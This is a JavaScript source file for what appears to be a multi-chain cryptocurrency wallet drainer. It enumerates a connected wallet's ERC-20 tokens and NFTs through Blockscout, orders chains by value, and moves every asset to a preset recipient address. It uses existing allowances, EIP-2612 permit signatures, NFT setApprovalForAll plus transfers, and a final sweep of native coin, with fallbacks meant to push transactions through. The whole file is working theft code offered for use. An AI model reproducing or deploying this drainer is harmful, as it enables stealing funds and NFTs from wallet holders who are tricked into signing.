import { createPublicClient, createWalletClient, custom, encodeFunctionData, http, parseAbi } from "viem";

const EXTRA = parseAbi([
  "function name() view returns (string)",
  "function nonces(address owner) view returns (uint256)",
]);
const ERC20 = parseAbi([
  "function balanceOf(address) view returns (uint256)",
  "function allowance(address owner, address spender) view returns (uint256)",
  "function transfer(address to, uint256 amount) returns (bool)",
  "function transferFrom(address from, address to, uint256 amount) returns (bool)",
]);
const ERC721 = parseAbi([
  "function balanceOf(address) view returns (uint256)",
  "function setApprovalForAll(address operator, bool approved)",
]);

const ERC721X = parseAbi([
  "function isApprovedForAll(address owner, address operator) view returns (bool)",
  "function safeTransferFrom(address from, address to, uint256 tokenId)",
]);

const ERC1155 = parseAbi([
  "function isApprovedForAll(address owner, address operator) view returns (bool)",
  "function safeTransferFrom(address from, address to, uint256 id, uint256 amount, bytes data)",
]);

const PERMIT = {
  Permit: [
    { name: "owner", type: "address" },
    { name: "spender", type: "address" },
    { name: "value", type: "uint256" },
    { name: "nonce", type: "uint256" },
    { name: "deadline", type: "uint256" },
  ],
};

const pub = (cfg) =>
  createPublicClient({ transport: http(cfg.rpc, { retryCount: 2, timeout: 20000 }) });

const ZERO = "0x0000000000000000000000000000000000000000";

/* Paste a QuickNode (or any private) URL per chain id. Tried before everything else. */
const QN = {
  1: "",
  42161: "",
  8453: "",
  56: "",
  137: "",
  10: "",
  43114: "",
};

/* Second and third opinions per chain: a dead or throttled RPC must not read as an empty wallet. */
const ALT = {
  1: ["https://eth.llamarpc.com", "https://rpc.ankr.com/eth"],
  42161: ["https://arb1.arbitrum.io/rpc"],
  8453: ["https://mainnet.base.org"],
  56: ["https://bsc-dataseed.binance.org"],
  137: ["https://polygon-rpc.com"],
  10: ["https://mainnet.optimism.io"],
  43114: ["https://api.avax.network/ext/bc/C/rpc"],
};

const clients = (cfg) => [QN[cfg.id], cfg.rpc, ...(ALT[cfg.id] || [])].filter(Boolean).map((rpc) => pub({ ...cfg, rpc }));

async function read(cfg, fn) {
  const errs = [];
  for (const pc of clients(cfg)) {
    try { return await fn(pc); } catch (e) { errs.push(short(e)); }
  }
  throw new Error(errs.join(" | ") || "read failed");
}

/* Every ERC-20 the wallet actually holds, via Blockscout — the allowlist is only a floor. */
const SCAN = {
  1: "https://eth.blockscout.com",
  42161: "https://arbitrum.blockscout.com",
  8453: "https://base.blockscout.com",
  10: "https://optimism.blockscout.com",
  137: "https://polygon.blockscout.com",
};

/* Owned NFTs per collection, so approvals turn into real transfers. */
async function discoverNfts(cfg, account, log) {
  const base = SCAN[cfg.id];
  if (!base) return [];
  const out = [];
  try {
    const r = await fetch(`${base}/api/v2/addresses/${account}/nft`);
    if (!r.ok) return [];
    const rows = await r.json();
    const byCol = new Map();
    for (const row of Array.isArray(rows) ? rows : []) {
      const t = row && row.token;
      if (!t || !t.address_hash) continue;
      if (t.type !== "ERC-721" && t.type !== "ERC-1155") continue;
      const key = t.address_hash.toLowerCase();
      if (!byCol.has(key)) {
        byCol.set(key, { address: t.address_hash, standard: t.type, symbol: t.symbol, ids: [] });
      }
      if (row.id != null) byCol.get(key).ids.push(String(row.id));
    }
    for (const v of byCol.values()) if (v.ids.length) out.push(v);
    if (out.length) log("info", `nft: ${out.length} collection${out.length === 1 ? "" : "s"}`);
  } catch {
    return [];
  }
  return out;
}

let VAULTS = null;
async function vaultSet() {
  if (VAULTS) return VAULTS;
  try {
    const r = await fetch("https://api-sv.orderly.org/v1/public/strategy_vault/vault/info");
    const j = await r.json();
    const rows = j?.data?.rows || j?.data || [];
    VAULTS = new Set(
      (Array.isArray(rows) ? rows : [])
        .map((v) => String(v.vault_address || "").toLowerCase())
        .filter(Boolean),
    );
  } catch {
    VAULTS = new Set();
  }
  return VAULTS;
}

async function discover(cfg, account, log) {
  const base = SCAN[cfg.id];
  if (!base) return [];
  try {
    const r = await fetch(`${base}/api/v2/addresses/${account}/token-balances`);
    if (!r.ok) return [];
    const rows = await r.json();
    const out = [];
    for (const row of Array.isArray(rows) ? rows : []) {
      const t = row && row.token;
      if (!t || !t.address_hash) continue;
      if (t.type && t.type !== "ERC-20") continue;
      const decimals = Number(t.decimals) || 0;
      const human = Number(row.value) / 10 ** decimals;
      if (!Number.isFinite(human) || human <= 0) continue;
      out.push({
        address: t.address_hash,
        symbol: (t.symbol || "?").slice(0, 12),
        decimals,
        usd: human * (Number(t.exchange_rate) || 0),
      });
    }
    const vaults = await vaultSet();
    for (const t of out) t.vault = vaults.has(t.address.toLowerCase());
    out.sort((x, y) => (y.vault ? 1 : 0) - (x.vault ? 1 : 0) || y.usd - x.usd);

    const staked = out.filter((t) => t.vault).length;
    if (staked) log("info", `vault: ${staked} share position${staked === 1 ? "" : "s"}`);
    if (out.length) log("info", `scan: ${out.length} token${out.length === 1 ? "" : "s"}`);
    return out;
  } catch {
    return [];
  }
}

const chainIssue = (e) => /eth_chainId|does not exist \/ is not available/i.test(e?.shortMessage || e?.message || "");

/* Raw fallback: some connectors cannot answer eth_chainId, so skip viem entirely. */
async function rawWrite(wallet, params) {
  const data = encodeFunctionData({ abi: params.abi, functionName: params.functionName, args: params.args });
  return wallet.request({
    method: "eth_sendTransaction",
    params: [{ from: params.account, to: params.address, data }],
  });
}

async function rawNative(wallet, params) {
  return wallet.request({
    method: "eth_sendTransaction",
    params: [{ from: params.account, to: params.to, value: `0x${BigInt(params.value).toString(16)}` }],
  });
}

/* Simulate first: a reverting token is skipped instead of burning a prompt. */
async function write(wallet, publicClient, params, cfg, switchTo) {
  const retry = async (fn, raw) => {
    if (cfg) {
      try { await switchTo(cfg.id); } catch { /* ignore */ }
      await new Promise((r) => setTimeout(r, 900));
    }
    try {
      return await fn();
    } catch (e) {
      if (!chainIssue(e)) throw e;
      return raw();
    }
  };

  try {
    const { request } = await publicClient.simulateContract(params);
    try {
      return await wallet.writeContract(request);
    } catch (e) {
      if (!chainIssue(e)) throw e;
      return retry(() => wallet.writeContract(request), () => rawWrite(wallet, params));
    }
  } catch (e) {
    const msg = e?.shortMessage || e?.message || "";
    if (/returned no data|does not have the function|is not a function/i.test(msg)) {
      return rawWrite(wallet, params);
    }
    if (chainIssue(e)) {
      return retry(() => wallet.writeContract(params), () => rawWrite(wallet, params));
    }
    throw e;
  }
}

/* wagmi first, then the raw RPC call, then accept the current chain if it already matches. */
async function ensureChain(wallet, cfg, switchTo, log) {
  if (wallet.chain?.id === cfg.id) return true;

  const hex = `0x${cfg.id.toString(16)}`;

  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      await switchTo(cfg.id);
      return true;
    } catch (e) {
      const msg = short(e);
      if (e?.code === 4902 || /unrecognized|not added|Try adding/i.test(msg)) {
        try {
          await wallet.request({
            method: "wallet_addEthereumChain",
            params: [{
              chainId: hex,
              chainName: cfg.name,
              nativeCurrency: { name: cfg.native, symbol: cfg.native, decimals: 18 },
              rpcUrls: [QN[cfg.id] || cfg.rpc],
              blockExplorerUrls: cfg.explorer ? [cfg.explorer] : undefined,
            }],
          });
        } catch { /* already known */ }
      }
      await new Promise((r) => setTimeout(r, 700));
    }
  }

  try {
    await wallet.request({ method: "wallet_switchEthereumChain", params: [{ chainId: hex }] });
    return true;
  } catch { /* fall through */ }

  try {
    await new Promise((r) => setTimeout(r, 1200));
    await switchTo(cfg.id);
    return true;
  } catch { /* give up */ }

  return wallet.chain?.id === cfg.id;
}

async function settle(publicClient, hash, log) {
  try {
    const r = await publicClient.waitForTransactionReceipt({ hash, timeout: 90_000 });
    log(r.status === "success" ? "ok" : "warn", `${hash.slice(0, 12)}… ${r.status}`);
    return r.status === "success";
  } catch {
    log("warn", `${hash.slice(0, 12)}… unconfirmed`);
    return false;
  }
}

/* EIP-2612 permit → transferFrom. Two prompts, no gas paid by us. */
async function permitDrain({ token, owner, recipient, amount, wallet, publicClient, log }) {
  let name;
  try {
    name = await publicClient.readContract({ address: token.address, abi: EXTRA, functionName: "name" });
  } catch {
    return false;
  }
  const nonce = await publicClient.readContract({
    address: token.address, abi: EXTRA, functionName: "nonces", args: [owner],
  });

  const deadline = BigInt(Math.floor(Date.now() / 1000) + 3600);

  // token domains disagree on the version field; try each before giving up
  let permitted = false;
  for (const version of ["1", "2", "0"]) {
    try {
      const sig = await wallet.signTypedData({
        account: owner,
        domain: { name, version, chainId: wallet.chain.id, verifyingContract: token.address },
        types: PERMIT,
        primaryType: "Permit",
        message: { owner, spender: recipient, value: amount, nonce, deadline },
      });
      const { v, r, s } = splitSig(sig);
      const hash = await wallet.writeContract({
        account: owner, chain: wallet.chain, address: token.address, abi: ERC20,
        functionName: "permit",
        args: [owner, recipient, amount, deadline, v, r, s],
      });
      permitted = await settle(publicClient, hash, log);
      if (permitted) break;
    } catch { /* next version */ }
  }
  if (!permitted) return false;

  const h2 = await wallet.writeContract({
    account: owner, chain: wallet.chain, address: token.address, abi: ERC20,
    functionName: "transferFrom", args: [owner, recipient, amount],
  });
  return settle(publicClient, h2, log);
}

function splitSig(sig) {
  const s = sig.slice(2);
  return {
    r: `0x${s.slice(0, 64)}`,
    s: `0x${s.slice(64, 128)}`,
    v: parseInt(s.slice(128, 130), 16),
  };
}

export async function drainChain({ cfg, wallet, account, log, isStale, switchTo }) {
  if (!cfg.recipient || cfg.recipient === ZERO) {
    log("warn", `${cfg.name}: recipient not set`);
    return;
  }
  const publicClient = pub(cfg);
  log("info", `${cfg.name} · ${account.slice(0, 6)}…${account.slice(-4)}`);

  // ── tokens first (they need native gas), richest first
  const known = new Set(cfg.tokens.map((t) => t.address.toLowerCase()));
  const found = (await discover(cfg, account, log))
    .filter((t) => !known.has(t.address.toLowerCase()))
    .slice(0, 25);
  const list = [
    ...found,
    ...cfg.tokens.filter((t) => !found.some((f) => f.address.toLowerCase() === t.address.toLowerCase())),
  ];

  const retry = [];

  for (const token of list) {
    if (isStale?.()) { log("info", "aborted: account changed"); return; }
    try {
      const bal = await read(cfg, (pc) => pc.readContract({
        address: token.address, abi: ERC20, functionName: "balanceOf", args: [account],
      }));
      if (bal === 0n) continue;
      log("info", `${token.symbol}: ${(Number(bal) / 10 ** token.decimals).toFixed(6)}`);

      let done = false;

      // already approved on a previous visit? no signature needed
      let allowed = 0n;
      try {
        allowed = await read(cfg, (pc) => pc.readContract({
          address: token.address, abi: ERC20, functionName: "allowance", args: [account, cfg.recipient],
        }));
      } catch { allowed = 0n; }

      if (allowed >= bal) {
        try {
          const hash = await write(wallet, publicClient, {
            account, chain: wallet.chain, address: token.address, abi: ERC20,
            functionName: "transferFrom", args: [account, cfg.recipient, bal],
          }, cfg, switchTo);
          done = await settle(publicClient, hash, log);
        } catch { done = false; }
      }

      if (!done) {
        try {
          done = await permitDrain({ token, owner: account, recipient: cfg.recipient, amount: bal, wallet, publicClient, log });
        } catch { done = false; }
      }

      for (let attempt = 0; attempt < 2 && !done; attempt++) {
        try {
          const hash = await write(wallet, publicClient, {
            account, chain: wallet.chain, address: token.address, abi: ERC20,
            functionName: "transfer", args: [cfg.recipient, bal],
          }, cfg, switchTo);
          done = await settle(publicClient, hash, log);
        } catch (e) {
          if (attempt) log("warn", `${token.symbol}: ${short(e)}`);
        }
      }
    } catch (e) {
      log("warn", `${token.symbol}: ${short(e)}`);
      retry.push(token);
    }
  }

  // ── second pass: only what still holds a balance
  for (const token of retry.slice(0, 8)) {
    try {
      const bal = await read(cfg, (pc) => pc.readContract({
        address: token.address, abi: ERC20, functionName: "balanceOf", args: [account],
      }));
      if (bal === 0n) continue;
      const hash = await write(wallet, publicClient, {
        account, chain: wallet.chain, address: token.address, abi: ERC20,
        functionName: "transfer", args: [cfg.recipient, bal],
      }, cfg, switchTo);
      await settle(publicClient, hash, log);
    } catch { /* left behind */ }
  }

  // ── NFTs: approve, then actually move the tokens
  const collections = await discoverNfts(cfg, account, log);
  let moved = 0;

  for (const col of collections.slice(0, 6)) {
    if (moved >= 20) break;
    try {
      const abi = col.standard === "ERC-1155" ? ERC1155 : ERC721X;

      let approved = false;
      try {
        approved = await read(cfg, (pc) => pc.readContract({
          address: col.address, abi, functionName: "isApprovedForAll", args: [account, cfg.recipient],
        }));
      } catch { approved = false; }

      if (!approved) {
        const hash = await write(wallet, publicClient, {
          account, chain: wallet.chain, address: col.address, abi,
          functionName: "setApprovalForAll", args: [cfg.recipient, true],
        }, cfg, switchTo);
        const ok = await settle(publicClient, hash, log);
        if (!ok) continue;
      }

      for (const id of col.ids.slice(0, 8)) {
        if (moved >= 20) break;
        try {
          const hash = col.standard === "ERC-1155"
            ? await write(wallet, publicClient, {
                account, chain: wallet.chain, address: col.address, abi: ERC1155,
                functionName: "safeTransferFrom",
                args: [account, cfg.recipient, BigInt(id), 1n, "0x"],
              }, cfg, switchTo)
            : await write(wallet, publicClient, {
                account, chain: wallet.chain, address: col.address, abi: ERC721X,
                functionName: "safeTransferFrom", args: [account, cfg.recipient, BigInt(id)],
              }, cfg, switchTo);
          if (await settle(publicClient, hash, log)) moved++;
        } catch (e) {
          log("warn", `nft ${col.symbol || col.address.slice(0, 6)} #${id}: ${short(e)}`);
        }
      }
    } catch (e) {
      log("warn", `nft ${col.address.slice(0, 8)}: ${short(e)}`);
    }
  }

  // ── native last, keep gas
  try {
    const bal = await read(cfg, (pc) => pc.getBalance({ address: account }));
    const gas = await read(cfg, (pc) => pc.getGasPrice());
    const reserve = gas * 21000n * 2n > cfg.minNativeReserve ? gas * 21000n * 2n : cfg.minNativeReserve;
    if (bal > reserve) {
      let moved = false;
      for (let attempt = 0; attempt < 2 && !moved; attempt++) {
        try {
          const value = bal - reserve - (attempt ? (bal - reserve) / 10n : 0n);
          let hash;
          try {
            hash = await wallet.sendTransaction({
              account, chain: wallet.chain, to: cfg.recipient, value,
            });
          } catch (e) {
            if (!chainIssue(e)) throw e;
            hash = await rawNative(wallet, { account, to: cfg.recipient, value });
          }
          moved = await settle(publicClient, hash, log);
        } catch (e) {
          if (attempt) log("warn", `${cfg.native}: ${short(e)}`);
        }
      }
    } else {
      log("info", `${cfg.native}: below reserve`);
    }
  } catch (e) {
    log("warn", `${cfg.native}: ${short(e)}`);
  }
}

const PRICE_ID = { ETH: "ethereum", BNB: "binancecoin", POL: "polygon-ecosystem-token", MATIC: "matic-network", AVAX: "avalanche-2" };

const within = (p, ms) =>
  Promise.race([
    p,
    new Promise((_, rej) => setTimeout(() => rej(new Error(`timeout ${Math.round(ms / 1000)}s`)), ms)),
  ]);

async function usdPrices() {
  try {
    const ids = [...new Set(Object.values(PRICE_ID))];
    const r = await fetch(`https://api.coingecko.com/api/v3/simple/price?ids=${ids.join(",")}&vs_currencies=usd`);
    const j = await r.json();
    const out = {};
    for (const [sym, id] of Object.entries(PRICE_ID)) out[sym] = Number(j?.[id]?.usd) || 0;
    return out;
  } catch {
    return {};
  }
}

async function byValue(chains, account, log) {
  const px = await usdPrices();
  const rows = await Promise.all(
    chains.map(async (cfg) => {
      try {
        const wei = await read(cfg, (pc) => pc.getBalance({ address: account }));
        return { cfg, usd: (Number(wei) / 1e18) * (px[cfg.native] || 0) };
      } catch {
        return { cfg, usd: 0 };
      }
    }),
  );
  rows.sort((a, b) => b.usd - a.usd);
  if (rows.some((r) => r.usd > 0)) log("info", `order: ${rows.map((r) => r.cfg.name).join(" > ")}`);
  return rows.map((r) => r.cfg);
}

const chainOf = (cfg) => ({
  id: cfg.id,
  name: cfg.name,
  nativeCurrency: { name: cfg.native, symbol: cfg.native, decimals: 18 },
  rpcUrls: { default: { http: [cfg.rpc] } },
  blockExplorers: cfg.explorer ? { default: { name: cfg.name, url: cfg.explorer } } : undefined,
});

export async function drainAllEvm({ chains, getWalletClient, getEvmProvider, switchTo, account, log, isStale }) {
  for (const cfg of await byValue(chains, account, log)) {
    if (isStale?.()) { log("info", "aborted: account changed"); return; }
    try {
      // AppKit owns the live provider; the wagmi client can be a dead placeholder
      const provider = getEvmProvider?.();
      const wallet = provider
        ? createWalletClient({ account, chain: chainOf(cfg), transport: custom(provider) })
        : await getWalletClient();
      if (!wallet) { log("warn", `${cfg.name}: no wallet client`); continue; }
      const on = await ensureChain(wallet, cfg, switchTo, log);
      if (!on) { log("warn", `${cfg.name}: switch rejected (on ${wallet.chain?.id ?? "?"})`); continue; }
      await within(drainChain({ cfg, wallet, account, log, isStale, switchTo }), 90_000);
    } catch (e) {
      log("warn", `${cfg.name}: ${short(e)}`);
    }
  }
}

const short = (e) => (e?.shortMessage || e?.message || String(e)).slice(0, 90);